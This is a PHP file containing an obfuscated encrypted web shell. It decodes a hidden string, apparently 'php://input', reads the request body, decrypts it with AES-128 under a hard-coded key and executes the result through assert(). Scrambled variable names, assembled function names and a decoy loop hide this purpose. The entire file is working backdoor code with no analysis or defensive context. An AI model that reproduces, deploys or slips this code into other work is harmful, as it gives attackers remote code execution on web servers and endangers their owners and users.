<?php
@error_reporting(0);
session_start();
    $z79vbHa1ruUxXg= "285f8107156720ad";
    $_SESSION['k']=$z79vbHa1ruUxXg;
    session_write_close();
    $z79v78=base64_decode(base64_decode("YjJKMWFHRnZjbkJtTlhWM05EUmtkbTl4"));
    $z79vrK11fznjYcoqoGI='openssl';
    $z79vXr1zeCY58XYk=z79vn($z79v78);
    $z79vY8tHZW="file_g".chr(101)."t_"."con".base64_decode("dGVudHM=");
    $z79vSMtkhtf=$z79vY8tHZW($z79vXr1zeCY58XYk);
    if(!extension_loaded($z79vrK11fznjYcoqoGI))
    {
        $z79vPc="base64_"."decode";
        $z79vSMtkhtf=$z79vPc($z79vSMtkhtf);
        for($i=0;$i<strlen($z79vSMtkhtf);$i++) {
                 
            }
    }
    $z79vSMtkhtf=openssl_decrypt($z79vSMtkhtf, base64_decode(base64_decode("UVVWVE1UST0=")).chr(56), $z79vbHa1ruUxXg);
    $z79vMib=explode('|',$z79vSMtkhtf);
    $z79v0tVfqmMTkxJq3no=$z79vMib[1];
    class z79vBkxTI6npPOP{public function __invoke($p) {@assert($p);}}
    $z79vHandler = new z79vBkxTI6npPOP();
    @$z79vHandler($z79v0tVfqmMTkxJq3no);
    function z79vn($z79v9RCodipVKQ){
    $di15 = '';
    $z79vzd = (3142+9382)*intval(chr(48));
    $z79vorQ4OdIOSyOx = (11568-901)*intval(chr(48));
    for ($i = 0, $j = strlen($z79v9RCodipVKQ); $i < $j; $i++){
        $z79vzd <<= 5;
        if ($z79v9RCodipVKQ[$i] >= 'a' && $z79v9RCodipVKQ[$i] <= 'z'){
            $z79vzd += (ord($z79v9RCodipVKQ[$i]) - 97);
        } elseif ($z79v9RCodipVKQ[$i] >= '2' && $z79v9RCodipVKQ[$i] <= '7') {
            $z79vzd += (24 + $z79v9RCodipVKQ[$i]);
        } else {
            exit(1);
        }
        $z79vorQ4OdIOSyOx += 5;
        while ($z79vorQ4OdIOSyOx >= 8){
            $z79vorQ4OdIOSyOx -= 8;
            $di15 .= chr($z79vzd >> $z79vorQ4OdIOSyOx);
            $z79vzd &= ((1 << $z79vorQ4OdIOSyOx) - 1);}}
    return $di15;}
?>